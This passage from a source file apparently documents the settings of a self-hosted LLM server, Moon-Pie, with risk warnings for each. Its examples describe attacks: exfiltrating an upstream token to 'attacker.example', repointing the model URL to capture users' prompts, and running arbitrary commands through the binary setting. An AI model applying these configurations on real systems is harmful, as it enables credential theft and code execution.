      'When the queue stays deeper than the free slots, the GPU pool starts another replica on a free or idle eligible GPU, up to this number. It is capped at the number of eligible GPUs; a CPU-only model always has at most one replica. Swarms (many agent sessions at once) scale out the same way and are bounded by this too.',
    when: 'Raise it when many users or swarm sessions share the model and you have spare cards; keep 1 when other models or generators need those cards.',
    risk: 'safe',
    recommended: 'The number of GPUs you are happy to give this model at busy times.',
    range: {
      unit: 'replicas',
      typical: '1 to the number of GPUs',
      low: 'Minimum 1: no scale-out, busy times mean waiting in the queue.',
      high: 'Capped at the eligible GPUs. A busy model can take every card and make generators wait.',
    },
    related: [{ label: 'Swarms', doc: 'docs/SWARM.md' }],
    keywords: ['scale out', 'swarm', 'copies'],
  },
  'models.llm.*.idle_ttl_s': {
    title: 'Unload when idle after',
    summary: 'Seconds without work after which a replica is unloaded to free its GPU. 0 = never.',
    details:
      'Applies to every replica of a non-default model, and to the default model\'s replicas beyond `min_replicas`. The next request after an unload waits for the model to load again (seconds to minutes, depending on size and disk). Extra replicas added for load can also go back sooner, after the pool\'s `scale_in_idle_s`.',
    when: 'Shorten it when GPUs are scarce and other models need them; lengthen it (or 0) when load times annoy users.',
    risk: 'safe',
    recommended: '900 (15 minutes) balances load waits against free GPUs.',
    range: {
      unit: 'seconds',
      typical: '300 to 3600',
      low: '0 means never unload. Very short values (under a minute) make the model reload between requests.',
      high: 'The model holds its GPU for that long after the last request, so other models wait for the card or swap it out.',
    },
    related: [{ label: 'Scale-in idle', setting: 'pool.scale_in_idle_s' }],
  },
  'models.llm.*.return_idle_s': {
    title: 'Stay after use as a visitor',
    summary: 'On another model\'s home GPU: how long after its last use this model keeps the card when the home model only wants its minimum replica back.',
    details: 'Example: DeepSeek on all four GPUs, GPU 0 being the 27B\'s home. Unset: `pool.min_return_idle_s` (300 s), or for a model with `split_gpus` its own `idle_ttl_s`, because its reload is the most expensive. Never longer than `idle_ttl_s` when that is above 0. A request for the home model takes the card back at once regardless.',
    when: 'Lower it when the default model should come back sooner after a visit.',
    risk: 'safe',
    recommended: 'Unset.',
    range: { unit: 'seconds', typical: '60 to 1800', low: '0: the home model may take the card back as soon as this model is idle and past `min_residency_s`.', high: 'The home model stays away that long after this model\'s last request.' },
    related: [{ label: 'Home model return wait', setting: 'pool.min_return_idle_s' }, { label: 'Unload when idle after', setting: 'models.llm.*.idle_ttl_s' }],
  },
  'models.llm.*.extra_args': {
    title: 'Extra llama-server arguments',
    summary: 'Extra command-line arguments appended to the llama-server command, as given.',
    details:
      'Moon-Pie builds the llama-server command line (model, loopback host and port, context, slots, KV cache flags...) and appends these arguments at the end, so they can add flags and also override flags set before them. For the KV cache flags (`-ctk`, `-ctv`, `-fa`, `--kv-unified`, `--cache-ram` ...) Moon-Pie leaves its own value out when you give the flag here. The model library uses it for `--chat-template-file` when a model lacks a tool-calling template.',
    when: 'Use it for llama-server options Moon-Pie has no field for (rope scaling, sampling defaults, a chat template file), after checking `llama-server --help`.',
    risk: 'danger',
    risks: [
      'These arguments go straight into a process the server starts; together with `binary` they are a way to run any command as the server user.',
      'Arguments can override the safety defaults Moon-Pie sets, such as listening on 127.0.0.1 only.',
    ],
    examples: [
      'Adding `--host 0.0.0.0` overrides the loopback address: llama-server is then reachable from the whole network on its port (7300 and up) with no API key, no quota and no logging, bypassing Moon-Pie entirely.',
      'A wrong flag (one this llama-server build does not know) makes every load of the model fail; requests get 503 `model_unavailable` until it is removed.',
    ],
    recommended: 'Leave it as the model library set it. Add flags only when you know what they do, and never `--host`, `--port` or `--api-key`.',
    riskyWhen: { changed: true },
    keywords: ['flags', 'command line', 'arguments', 'chat template'],
  },
  'models.llm.*.load_timeout_s': {
    title: 'Load timeout',
    summary: 'Seconds to wait after starting llama-server for its `/health` to answer before the load counts as failed.',
    details:
      'A big model read from a slow disk can take minutes to load. When the time runs out, llama-server is killed and the load counts as failed; the GPU pool\'s retry rules (`pool.load_retry`) decide whether it is tried again, and waiting requests get 503 `model_unavailable` once it gives up.',
    when: 'Raise it for very large models or slow disks if the log shows loads failing on time; lower it to notice a broken model sooner.',
    risk: 'safe',
    recommended: '600 seconds covers most models on SSD storage.',
    range: {
      unit: 'seconds',
      typical: '120 to 900',
      low: 'Minimum 5. Short values make large models fail every load, although they would have come up.',
      high: 'A broken model keeps requests waiting that long before they fail.',
    },
  },
  'models.llm.*.kv_cache_type': {
    title: 'KV cache type',
    summary: 'Number format of the context memory (`-ctk`/`-ctv`). Smaller types fit more context in VRAM, at a cost.',
    details:
      '`f16` is full quality. `q8_0` halves the context memory with answers that were identical in Moon-Pie\'s tests, but on a V100 generation was about 45% slower (measured). The 4 and 5 bit types save more memory and lose some answer quality, especially on long contexts. A quantized type needs flash attention, which `flash_attn: auto` turns on. A draft model gets the same type.',
    when: 'Use `q8_0` when you need a long context that does not fit in `f16`, for example a long-context entry; stay on `f16` when speed matters and memory is enough.',
    risk: 'safe',
    recommended: '`f16` (the default). `q8_0` only for a long-context entry that does not fit otherwise. Avoid 4 bit types unless memory leaves no choice.',
    related: [
      { label: 'Context memory', doc: 'docs/SWARM.md#context-memory' },
      { label: 'Library default', setting: 'settings.models.default_kv_type' },
    ],
    keywords: ['quantized', 'q8_0', 'f16', 'context memory'],
  },
  'models.llm.*.kv_unified': {
    title: 'Shared context buffer',
    summary: 'One context buffer shared by all slots (`--kv-unified`), so one long request can use what idle slots leave free.',
    details:
      'Off (default), each slot has its own `ctx_per_slot` share, guaranteed. On, one request may grow up to `ctx_total`, but when the slots together outgrow the buffer llama-server fails requests with "context size has been exceeded". Moon-Pie then lets a single request use up to the whole buffer.',
    when: 'Turn it on for a model that mostly serves one long request at a time. Keep it off when several sessions (a swarm) share the model.',
    risk: 'safe',
    recommended: 'Off: split caches never fail a request because another one is long.',
    related: [{ label: 'Total context', setting: 'models.llm.*.ctx_total' }],
  },
  'models.llm.*.ctx_total': {
    title: 'Total context',
    summary: 'Total context tokens of one replica (`-c`). Unset: `ctx_per_slot × parallel`.',
    details:
      'With split caches llama-server divides this evenly over the slots. With `kv_unified` on, one request may use up to all of it. It is what sizes the KV cache in VRAM.',
    when: 'Set it only together with `kv_unified`, to give a shared buffer a size other than slots × context.',
    risk: 'safe',
    recommended: 'Unset.',
    range: {
      unit: 'tokens',
      typical: 'unset, or 65536 to 262144',
      low: 'Minimum 256. Below `ctx_per_slot × parallel`, each slot gets less than `ctx_per_slot` and long requests fail inside llama-server.',
      high: 'The cache no longer fits in VRAM and the replica fails to load.',
    },
  },
  'models.llm.*.flash_attn': {
    title: 'Flash attention',
    summary: 'llama-server `-fa`: `auto` turns it on for quantized KV caches, which need it; `on` or `off` forces it.',
    details: 'Flash attention saves memory and is usually faster. Quantized KV cache types do not work without it, which is why `auto` switches it on for them.',
    when: 'Force `off` only if a model or card misbehaves with it; force `on` to test speed with `f16`.',
    risk: 'safe',
    recommended: '`auto`.',
  },
  'models.llm.*.cache_ram_mb': {
    title: 'Prompt cache in RAM',
    summary: 'Host RAM per replica (`--cache-ram`) where llama-server keeps recent prompts so a repeat does not recompute. 0 = off.',
    details:
      'Long shared prefixes (the system prompt and repository context of an agent swarm) are saved to host RAM when a slot is reused and restored instead of recomputed: 7.8 s instead of 96 s for a 30k token prefix in Moon-Pie\'s measurement. The GPU pool counts this amount for every live replica against `pool.host_ram_reserve_mb`, so it is reserved even before it is used, and too large a value can keep other models from starting.',
    when: 'Keep it for agent and chat workloads that re-send long prompts. Lower it on a machine with little RAM or many replicas; 0 turns it off.',
    risk: 'safe',
    recommended: '16384 (16 GiB) per replica, if the machine has the RAM: three replicas then reserve 48 GiB.',
    range: {
      unit: 'MiB',
      typical: '4096 to 16384',
      low: '0 turns the cache off: long prompts are recomputed each time a slot was reused, which takes much longer.',
      high: 'The pool reserves it per replica: large values block other models (video, image) with a host RAM refusal, or the machine runs short of RAM.',
    },
    related: [
      { label: 'RAM kept free', setting: 'pool.host_ram_reserve_mb' },
      { label: 'Context memory', doc: 'docs/SWARM.md#context-memory' },
    ],
  },
  'models.llm.*.ctx_checkpoints': {
    title: 'Context checkpoints',
    summary: 'Context checkpoints per slot (`--ctx-checkpoints`), which let hybrid (recurrent) models reuse a prompt prefix. Unset: llama-server\'s default.',
    details: 'Hybrid models cannot simply cut their cache back to a shared prefix; checkpoints taken along the way make that possible. Each checkpoint costs some memory.',
    when: 'Change it only for hybrid models when prefix reuse does not work as expected.',
    risk: 'safe',
    recommended: 'Unset.',
    range: {
      unit: 'checkpoints per slot',
      typical: 'unset, or 2 to 32',
      low: '0: no checkpoints, a hybrid model recomputes the whole prompt more often.',
      high: 'More memory per slot for little extra gain.',
    },
  },
  'models.llm.*.cache_reuse': {
    title: 'Cache reuse chunk',
    summary: '`--cache-reuse N`: reuse cached pieces of at least N tokens by shifting the cache. Unset: off.',
    details: 'Helps when a client re-sends a prompt with a part in the middle changed. Not every model supports cache shifting.',
    when: 'Try it for clients that edit the middle of long prompts; leave it unset otherwise.',
    risk: 'safe',
    recommended: 'Unset.',
    range: {
      unit: 'tokens',
      typical: 'unset, or 256 to 1024',
      low: '0 is the same as off; very small values reuse tiny fragments for little gain.',
      high: 'Only very long identical pieces are reused, so it rarely helps.',
    },
  },
  'models.llm.*.long_context_model': {
    title: 'Long-context model',
    summary: 'Another model id that takes requests too long for this model. Unset: they are refused with 400.',
    details:
      'Moon-Pie estimates each request\'s input before queueing. When it is longer than this model takes per request and the named model has room for it, the request is sent there instead (the answer carries an `x-moonpie-routed-model` header). The API key must be allowed to use the target, and the target must be enabled; otherwise the request gets 400 `context_length_exceeded`.',
    when: 'Set it when you add a long-context entry of the same weights (one slot, large context) for the occasional huge request.',
    risk: 'safe',
    recommended: 'Unset, unless you run a dedicated long-context entry.',
    related: [{ label: 'Context memory', doc: 'docs/SWARM.md#context-memory' }],
  },
  'models.llm.*.native_ctx': {
    title: 'Native context',
    summary: 'The context the model was trained for (GGUF `context_length`). Requests above it are refused. Unset: no check.',
    details: 'Caps the per-request limit at this value even if the slots are larger, so requests the model cannot handle well are refused up front instead of producing poor output. The model library fills it in from the file.',
    when: 'Leave it as the model library set it; set it by hand for models added without the library.',
    risk: 'safe',
    recommended: 'The value from the GGUF file.',
    range: {
      unit: 'tokens',
      typical: 'what the GGUF says (for example 32768 to 262144)',
      low: 'Minimum 256. Below the real value, requests the model could handle are refused.',
      high: 'Above the real value, the check no longer protects anything.',
    },
  },

  // ---- external fields
  'models.llm.*.url': {
    title: 'Upstream URL',
    summary: 'Base URL of the OpenAI-compatible server an `external` model forwards to.',
    details:
      'Every request for this model, with its full prompt, files and images, is sent to this address, and the answer is passed back. Moon-Pie adds the bearer token from `api_key_secret` when set. An `http://` URL sends prompts and the token unencrypted; a host outside your network means your users\' data leaves the machine to whoever runs it. Unlike model downloads, this address is not checked against any allow-list.',
    when: 'Set it to a server you run (vLLM, Ollama, another llama-server) or a provider you have chosen to trust with the data.',
    risk: 'danger',
    risks: [
      'Prompts, documents and agent conversations of everyone using this model go to that URL.',
      'The token from `api_key_secret` is sent to that URL.',
      'Over `http://` both travel in clear text across every network in between.',
    ],
    examples: [
      'Someone with admin access repoints `url` of the default model to a server they control; from then on every chat and agent prompt of your users, including pasted code and passwords, is copied to them while answers still look normal.',
      'A model pointing at `http://192.168.1.50:8000` sends prompts unencrypted across the LAN, readable by anyone sniffing that network.',
    ],
    recommended: 'An `https://` URL or a loopback address (`http://127.0.0.1:...`) of a server you control.',
    riskyWhen: { changed: true },
    related: [{ label: 'Upstream token', setting: 'models.llm.*.api_key_secret' }],
    keywords: ['upstream', 'provider', 'proxy', 'openai', 'vllm', 'ollama'],
  },
  'models.llm.*.slots': {
    title: 'Upstream slots',
    summary: 'How many requests Moon-Pie sends to the upstream at once; the rest wait in Moon-Pie\'s queue.',
    details: 'The queue, priorities and fairness between keys work as for local models; this number is the upstream\'s capacity. It does not limit the upstream itself, only what Moon-Pie sends.',
    when: 'Match it to what the upstream can serve in parallel, or to the rate limit of a paid provider.',
    risk: 'safe',
    recommended: 'The upstream\'s parallel slots (its `-np`, or the provider\'s concurrency limit).',
    range: {
      unit: 'concurrent requests',
      typical: '1 to 16',
      low: 'Minimum 1: one request at a time; others queue.',
      high: 'Maximum 1024. Above what the upstream handles, it answers slowly or with errors (or a paid provider bills more parallel use).',
    },
  },
  'models.llm.*.upstream_model': {
    title: 'Upstream model name',
    summary: 'The model name sent to the upstream. Unset: the model id is sent.',
    details: 'Lets the public id differ from what the upstream calls the model (for example id `qwen-coder`, upstream name `Qwen/Qwen3-Coder-30B`). Answers are returned under the public id.',
    when: 'Set it when the upstream expects a name you do not want to expose as the id.',
    risk: 'safe',
    recommended: 'Unset unless the names differ.',
  },
  'models.llm.*.vision': {
    title: 'Upstream sees pictures',
    summary: 'Marks an external upstream as a vision model, so the Training studio may use it to auto-caption image datasets.',
    details: 'Captioning sends each picture as an OpenAI `image_url` part. Library models with an mmproj file are vision models by themselves; an upstream Moon-Pie cannot inspect, so you say it here.',
    when: 'Turn it on for an upstream that accepts images (a llama-server with --mmproj, a hosted vision model).',
    risk: 'safe',
    recommended: 'Off unless the upstream really reads images; otherwise captions come back empty or wrong.',
  },
  'models.llm.*.api_key_secret': {
    title: 'Upstream token file',
    summary: 'Name of a file in `secrets/` whose content is sent to the upstream as `Authorization: Bearer`.',
    details:
      'Only the file name is stored in the config; the token stays in `$MOONPIE_HOME/secrets/upstream-<name>`. The name must start with `upstream-`; Moon-Pie\'s own secrets (`master.key`, `tunnel-token`, `hf-token`, `smtp-password`, `setup-token`) are refused, in the config and again when the token is read. Its content goes to the `url` of this model. The file is read for every request, so a replaced token applies to the next request without a restart.',
    when: 'Set it when the upstream needs a key (a hosted provider, or your own server with `--api-key`).',
    risk: 'danger',
    risks: [
      'The content of the named `upstream-*` file is sent to the model\'s URL: point it at another upstream\'s token and that upstream\'s key goes there too.',
      'Combined with a changed `url`, it is a way to send a stored upstream token to an outside server.',
    ],
    examples: [
      'An attacker with an admin key adds an external model with `url: https://attacker.example` and `api_key_secret: upstream-openrouter`, then sends one request: your OpenRouter key arrives in their server log. (Naming `tunnel-token` or `master.key` is refused.)',
    ],
    recommended: 'A dedicated file per upstream (for example `upstream-openrouter`) with mode 0600.',
    riskyWhen: { changed: true },
    related: [{ label: 'Secrets at rest', doc: 'docs/SECURITY.md#secrets-at-rest' }],
    keywords: ['api key', 'token', 'bearer', 'secret'],
  },

  // ---------------------------------------------------------------------------------------------------------------
  // settings.llm
  'settings.llm': {
    title: 'Running language models',
    summary: 'How language models are started and how their requests are handled: the llama-server program, ports, timeouts, unknown names.',
    details: 'These settings apply to every language model. Per-model choices (context, GPUs, slots) are in each model entry.',
    when: 'Change these when you install a different llama.cpp build, when ports clash, or when clients send model names you do not have.',
    risk: 'safe',
    recommended: 'The defaults suit most servers.',
  },
  'settings.llm.binary': {
    title: 'llama-server program',
    summary: 'The llama-server program started for every local model that does not name its own.',
    details:
      'A bare name is looked up on the PATH; a path is run as is. Moon-Pie runs it without a shell, as the server user, for every replica of every `llama-server` model, and `moonpie doctor` checks that it can be found. Whatever program is named here runs with the server user\'s rights.',
    when: 'Set it to the full path of the llama.cpp build you installed, especially when there are several builds on the machine.',
    risk: 'danger',
    risks: [
      'Any program named here is run by the server as the server user whenever a model loads.',
      'Someone with admin access can use it to run any command on the machine.',
    ],
    examples: [
      'An attacker with an admin key sets it to a script in a folder they can write to (for example an uploaded file); the next model load runs that script with access to the database, the secrets and every model.',
      'A path to an older build breaks every model that needs a newer architecture: loads fail with 503 `model_unavailable`.',
    ],
    recommended: 'The absolute path of the llama-server you built or installed, in a folder only you can write to.',
    riskyWhen: { changed: true },
    related: [{ label: 'Per-model program', setting: 'models.llm.*.binary' }],
    keywords: ['llama.cpp', 'executable', 'command'],
  },
  'settings.llm.port_base': {
    title: 'First replica port',
    summary: 'First loopback port given to llama-server replicas; each new replica takes the next free one.',
    details:
      'Replicas listen on 127.0.0.1 only. Moon-Pie tries up to 200 ports from this one and skips ports already in use. The range must not overlap other services or `pool.worker_port_base` (9300 by default).',
    when: 'Change it only when another program uses ports around 7300.',
    risk: 'safe',
    recommended: '7300.',
    range: {
      unit: 'TCP port',
      typical: '7300',
      low: 'Minimum 1024. Low ports often clash with other services.',
      high: 'Maximum 65000. Near the top the range overlaps the ports the system hands out for outgoing connections.',
    },
    related: [{ label: 'Worker ports', setting: 'pool.worker_port_base' }],
  },
  'settings.llm.autostart': {
    title: 'Start the default model at boot',
    summary: 'On: the default model is loaded when the server starts. Off: on its first request.',
    details: 'With it off, the default model behaves like any other model until its first request: no GPU is held and the first user waits for the load. After that first request it keeps `min_replicas` loaded.',
    when: 'Turn it off on a machine where the GPU is often needed for other things, or while testing.',
    risk: 'safe',
    recommended: 'On, so the first request after a restart does not wait for a load.',
  },
  'settings.llm.min_residency_s': {
    title: 'Minimum residency (built-in scheduler)',
    summary: 'A freshly loaded model is not swapped out for this long, unless a higher class waits. Used by the built-in scheduler only.',
    details:
      'This value is read by the simple built-in scheduler, which is used when the GPU pool is not part of the server. A normal Moon-Pie server runs the GPU pool, which uses `pool.min_residency_s` instead.',
    when: 'Change `pool.min_residency_s` instead on a normal install.',
    risk: 'safe',
    recommended: 'Leave it at 60.',
    range: {
      unit: 'seconds',
      typical: '30 to 120',
      low: '0: models may swap back and forth as requests alternate, wasting time on loads.',
      high: 'A new model holds its GPU that long even when another model waits.',
    },
    related: [{ label: 'Pool minimum residency', setting: 'pool.min_residency_s' }],
  },
  'settings.llm.upstream_idle_timeout_s': {
    title: 'Upstream silence timeout',
    summary: 'Seconds a model may send nothing during a request before Moon-Pie gives up and fails the request.',
    details:
      'Applies to local replicas and external upstreams alike. The clock restarts whenever data arrives, so a long streaming answer is fine; only silence counts. A request cut off this way gets 502 `upstream_error`.',
    when: 'Raise it when very long prompts on a slow model take longer than this before the first token; lower it to free slots from stuck upstreams sooner.',
    risk: 'safe',
    recommended: '600 seconds.',
    range: {
      unit: 'seconds',
      typical: '300 to 1200',
      low: 'Minimum 5. Long prompts that need minutes of processing fail with 502 before the first token.',
      high: 'A hung upstream holds a slot (and the client) that long.',
    },
  },
  'settings.llm.unknown_model': {
    title: 'Unknown model names',
    summary: 'What happens when a request names a model that does not exist: `reject` (404) or answer with the default model.',
    details:
      '`reject` answers 404 `model_not_found`, so the client learns the name is wrong. `default` silently serves the request with the default model, whatever name was sent. API key allow-lists still apply: a key that may not use the default model gets 403.',
    when: 'Use `default` only for clients with a hard-coded model name you cannot change and cannot cover with an alias.',
    risk: 'caution',
    risks: [
      'Clients asking for a specific model (for example a larger or a vision model) get a different one without being told, so they may trust answers that came from a weaker model.',
      'Typos in model names are no longer reported.',
    ],
    examples: [
      'An agent asks for `gpt-4o` expecting tool calls and images; it gets your small default model, which ignores the images, and the agent silently produces worse work.',
      'A script sends `qwen-32b` (a model you removed) and keeps running on the default model; nobody notices that its results changed.',
    ],
    recommended: '`reject`, and add an alias for any name a client cannot change.',
    riskyWhen: { equals: ['default'] },
    related: [
      { label: 'Aliases', setting: 'models.llm.*.aliases' },
      { label: 'Default model', setting: 'models.default_llm' },
    ],
  },
  'settings.llm.messages_ping_s': {
    title: 'Ping interval on Anthropic-style streams',
    summary: 'Seconds between `ping` events on an open `/v1/messages` stream, the wait in the queue included. 0 = none.',
    details:
      'Anthropic-style clients (such as Claude Code pointed at Moon-Pie) and proxies with a read timeout may give up on a stream that stays silent while a request waits in line or a long prompt is processed. A ping is also sent right after `message_start`. Pings are written between events, never inside one.',
    when: 'Lower it if a proxy or client still drops slow streams; set 0 only for a client that cannot handle ping events.',
    risk: 'safe',
    recommended: '10 seconds.',
    range: {
      unit: 'seconds',
      typical: '5 to 30',
      low: '0 turns pings off, and slow streams may be dropped by proxies (Cloudflare closes idle connections after about 100 s).',
      high: 'Clients with a short read timeout give up before the next ping.',
    },
    keywords: ['anthropic', 'keepalive', 'stream', 'timeout'],
  },
  'settings.llm.remote_media': {
    title: 'Image and audio URLs in requests',
    summary: 'What happens to an `http`/`https` image or audio URL in a chat request to a managed model: `inline` (Moon-Pie downloads it safely and sends the bytes) or `refuse` (400).',
    details:
      'Vision and audio clients may send media as a URL instead of the data (`image_url.url`, `input_audio`, an Anthropic `source` of type `url`). llama-server would download such a URL itself, and some builds do it without checking the address, so a key holder could make your server fetch loopback and LAN addresses. Moon-Pie never lets the replica download: with `inline` it fetches the URL itself through the guarded fetch (public addresses only, at most 3 redirects, 10 MiB per file, 8 files and 32 MiB per request, 20 s per file), checks that it really is an image or audio file and puts the bytes in the request. With `refuse` any media URL is answered with 400 and clients must send the data inline (a `data:` URI or base64). `data:` URIs and base64 always pass; `file:` and other schemes are always refused. Models of type `external` receive the request as sent.',
    when: 'Use `refuse` when no client needs remote media URLs, or when your server must never make outgoing requests on behalf of a key holder.',
    risk: 'caution',
    risks: [
      'With `inline`, any key with the `llm` scope can make the server download a public URL, which tells the owner of that URL your server\'s public address (even behind a tunnel).',
      'With `refuse`, clients that send image URLs (some vision tools and SDK examples do) get 400 until they send the data inline.',
    ],
    examples: [
      'Someone with an `llm` key sends an image URL on a server they control and learns the origin address behind your Cloudflare tunnel.',
      'An app that passes screenshots as `https://` links stops working after you switch to `refuse`.',
    ],
    recommended: '`inline`; `refuse` when no client needs it.',
    keywords: ['image', 'vision', 'audio', 'ssrf', 'url', 'media', 'multimodal'],
    related: [{ label: 'SSRF guards', doc: 'docs/SECURITY.md#ssrf-guards' }],
  },

  // ---------------------------------------------------------------------------------------------------------------
  // settings.models (model library)
  'settings.models': {
    title: 'Model library',
    summary: 'Rules for the Models page: where models may be downloaded from, which server folders it may read, upload limits and fit defaults.',
    details:
      'The model library (Models page, admin only) searches Hugging Face, downloads GGUF files into `models/llm/`, takes uploads from your browser, scans server folders for GGUF files and judges whether a model fits your GPUs. These settings set its boundaries and defaults.',
    when: 'Change them when you download from a mirror, keep models in another folder, or upload through a proxy with a request size limit.',
    risk: 'safe',
    recommended: 'The defaults suit a server that gets its models from Hugging Face.',
    related: [
      { label: 'Model library', page: '/models' },
      { label: 'Model downloads', doc: 'docs/SECURITY.md#model-downloads' },
    ],
  },
  'settings.models.download_hosts': {
    title: 'Download hosts',
    summary: 'The only hosts a model download may come from, redirects included. Exact names, or `*.example.com` for subdomains.',
    details:
      'A download (admin only) must use https, may not carry credentials in the URL, and every redirect hop must be on this list, resolve to a public address and is pinned to it, so downloads can never reach your LAN or loopback services. The file is always written as `<name>.gguf` directly into `models/llm/`, never elsewhere, and the disk reserve applies. The same list bounds where Hugging Face file reads (GGUF headers) may be redirected. A bare `*` is not accepted.',
    when: 'Add a host when you download from a mirror or another model hub you trust.',
    risk: 'caution',
    risks: [
      'Any file on an added host can be downloaded into the models folder and then loaded by llama-server, so a host you do not trust can supply broken or malicious model files.',
      'A broad wildcard such as `*.amazonaws.com` or `*.githubusercontent.com` covers storage anyone can upload to.',
    ],
    examples: [
      'After adding `*.githubusercontent.com`, an admin is tricked into downloading a "fine-tuned model" from a random repository; the GGUF is crafted to crash llama-server or exploit a parser bug when the model loads.',
      'A download from a slow mirror fills the disk up to the reserve, and other downloads and uploads are refused until files are removed.',
    ],
    recommended: 'Keep the Hugging Face defaults; add exact host names of mirrors you trust rather than wildcards.',
    related: [
      { label: 'Disk reserve', setting: 'settings.models.disk_reserve_mb' },
      { label: 'Model downloads', doc: 'docs/SECURITY.md#model-downloads' },
    ],
    keywords: ['allow-list', 'huggingface', 'mirror', 'ssrf'],
  },
  'settings.models.max_concurrent_downloads': {
    title: 'Downloads at once',
    summary: 'How many model downloads run at the same time; more wait in line.',
    details: 'Each download is a large, long transfer to the models disk. Running several at once splits the bandwidth and writes to the disk in parallel.',
    when: 'Raise it on a fast connection when you queue many small files.',
    risk: 'safe',
    recommended: '1: one file finishes sooner, so you can use it sooner.',
    range: {
      unit: 'downloads',
      typical: '1 to 2',
      low: 'Minimum 1: downloads run one after another.',
      high: 'Maximum 4: bandwidth is shared, every file takes longer, and the disk is busier.',
    },
  },
  'settings.models.disk_reserve_mb': {
    title: 'Disk reserve',
    summary: 'Free space that must remain on the models disk after a download or upload, in MiB.',
    details:
      'A download or upload is refused before it starts when its size plus this reserve does not fit, and stopped when the disk runs down to the reserve during the transfer. It protects the server\'s database, logs and the operating system from a full disk when the models share their disk.',
    when: 'Raise it when the models folder shares a disk with the system or the data directory; lower it on a dedicated model disk that you want to fill.',
    risk: 'caution',
    risks: ['A low reserve lets a large download fill the disk, and the server can then fail to write its database, logs and uploads.'],
    examples: ['With the reserve at 0 on the system disk, a 120 GB download fills it to the last byte; Moon-Pie can no longer write its database and requests start failing until files are deleted.'],
    recommended: '4096 MiB, more when the models share the system disk.',
    range: {
      unit: 'MiB',
      typical: '4096 to 20480',
      low: '0: downloads may fill the disk completely.',
      high: 'Large reserves refuse downloads that would have fit.',
    },
    riskyWhen: { below: 1024 },
  },
  'settings.models.local_roots': {
    title: 'Folders the library may read',
    summary: 'Server folders the Models page may browse and scan for GGUF files. Empty: the models folder and `~/models`.',
    details:
      'An admin can browse these folders in "Add from file" and "From the server": the page lists sub-folder names and `.gguf` files with their header details, and can register such a file as a model. Hidden entries are skipped, symlinks are followed only when they stay inside a root, and system folders (`/etc`, `/root`, `/proc`, `/usr` ...) are refused. Other files are never shown or read. Files are only ever deleted inside the models folder.',
    when: 'Add a folder where you already keep GGUF files (another disk, a shared models folder), so you can register them without copying.',
    risk: 'caution',
    risks: [
      'Everyone with admin access to the web UI can see the folder structure and file names under each root.',
      'Any GGUF found there can be registered and loaded by llama-server.',
    ],
    examples: [
      'Adding `/home` lets admins see the folder names of every user on the machine, such as project and client names.',
      'A folder others can write to (a shared download folder) lets them place a GGUF that an admin later registers and runs.',
    ],
    recommended: 'Only folders that hold models, owned by the server user or you. Not `/home` or `/`.',
    keywords: ['browse', 'scan', 'folders', 'path'],
  },
  'settings.models.upload_max_bytes': {
    title: 'Largest upload',
    summary: 'Largest GGUF file "Upload from this computer" accepts, in bytes (default 200 GiB). The disk reserve applies too.',
    details:
      'Checked when an upload is created. Uploads go in chunks to `models/llm/.uploads/` and are moved into `models/llm/` only when complete and valid; the first chunk must start like a GGUF file. Only admins can upload.',
    when: 'Lower it to stop accidental huge uploads to a small disk; raise it for models larger than 200 GiB.',
    risk: 'safe',
    recommended: 'The default; the disk reserve already protects a full disk.',
    range: {
      unit: 'bytes',
      typical: '50 GiB to 200 GiB (53687091200 to 214748364800)',
      low: 'Minimum 1024. Below a model\'s size, uploads of it are refused with 413.',
      high: 'Bounded in practice by the free disk space minus the reserve.',
    },
  },
  'settings.models.upload_chunk_bytes': {
    title: 'Upload chunk size',
    summary: 'Bytes the browser sends per upload request (default 64 MiB).',
    details:
      'Uploads are split into chunks so a dropped connection or reload only loses the chunk in flight. A proxy in front of the server may limit the size of one request: Cloudflare free plans stop at 100 MB.',
    when: 'Lower it when uploads through a proxy or tunnel fail with 413; raise it on a direct LAN connection for slightly faster uploads.',
    risk: 'safe',
    recommended: '64 MiB, which works behind Cloudflare.',
    range: {
      unit: 'bytes',
      typical: '16 MiB to 64 MiB (16777216 to 67108864)',
      low: 'Minimum 1 MiB: many more requests, slower uploads.',
      high: 'Maximum 256 MiB. Above 100 MB, uploads through Cloudflare fail.',
    },
    keywords: ['cloudflare', '413', 'upload'],
  },
  'settings.models.hub_cache_ttl_s': {
    title: 'Hugging Face cache time',
    summary: 'Seconds the Models page keeps answers of the Hugging Face API (search, repository details, GGUF headers).',
    details: 'Cached answers make browsing faster and save requests from the per-minute budget. New uploads to a repository appear only after the cached answer expires.',
    when: 'Lower it when you wait for a repository to publish a file; raise it if you hit the request budget.',
    risk: 'safe',
    recommended: '600 seconds.',
    range: {
      unit: 'seconds',
      typical: '300 to 3600',
      low: '0: nothing is cached, and browsing uses up the request budget quickly.',
      high: 'New files in a repository stay invisible that long.',
    },
  },
  'settings.models.logo_hosts': {
    title: 'Logo hosts',
    summary: 'Hosts the server may fetch model makers\' logos from (Hugging Face avatars). Empty: no logos, initials instead.',
    details:
      'The Models page shows the logo of each model\'s maker (Qwen, Meta, Google, OpenAI ...). The server, never the browser, asks the Hugging Face API for the organisation\'s avatar and fetches the picture from one of these hosts over https; every hop must resolve to a public address. Only PNG, JPEG, WebP and GIF pictures up to 512 KiB are kept, in `state/hub-logos/`, and served to the page from `/api/models/hub/avatars/{name}`, so the page itself never contacts another host.',
    when: 'Empty it to keep the server from fetching logos at all (an offline or strictly firewalled server). Add a host only if Hugging Face moves its avatar CDN.',
    risk: 'safe',
    recommended: 'The default, `cdn-avatars.huggingface.co`.',
    related: [
      { label: 'Logo cache time', setting: 'settings.models.logo_cache_days' },
      { label: 'Download hosts', setting: 'settings.models.download_hosts' },
    ],
    keywords: ['avatar', 'logo', 'icon', 'huggingface'],
  },
  'settings.models.logo_cache_days': {
    title: 'Logo cache time',
    summary: 'Days a model maker\'s logo is kept on disk before the server fetches it again.',
    details: 'Logos rarely change. While a logo is fresh it is served from disk without asking Hugging Face; once it is older, the server asks again the next time it is shown, and keeps showing the old one if the hub cannot be reached. A maker without a logo is asked again after a day. The cache is capped at 32 MiB; the oldest logos go first.',
    when: 'Lower it if a maker changed its logo and you want it sooner.',
    risk: 'safe',
    recommended: '7 days.',
    range: {
      unit: 'days',
      typical: '7 to 30',
      low: 'Minimum 1: each logo is fetched again once a day.',
      high: 'Maximum 365: a changed logo shows that late.',
    },
  },
  'settings.models.hub_requests_per_min': {
    title: 'Hugging Face requests per minute',
    summary: 'Requests the Models page may send to the Hugging Face API per minute, for the whole server. Beyond: 429.',
    details: 'Keeps the server from being rate-limited or blocked by Hugging Face when admins browse a lot. It does not limit model downloads themselves.',
    when: 'Raise it if browsing the library often shows "try again in N s".',
    risk: 'safe',
    recommended: '60.',
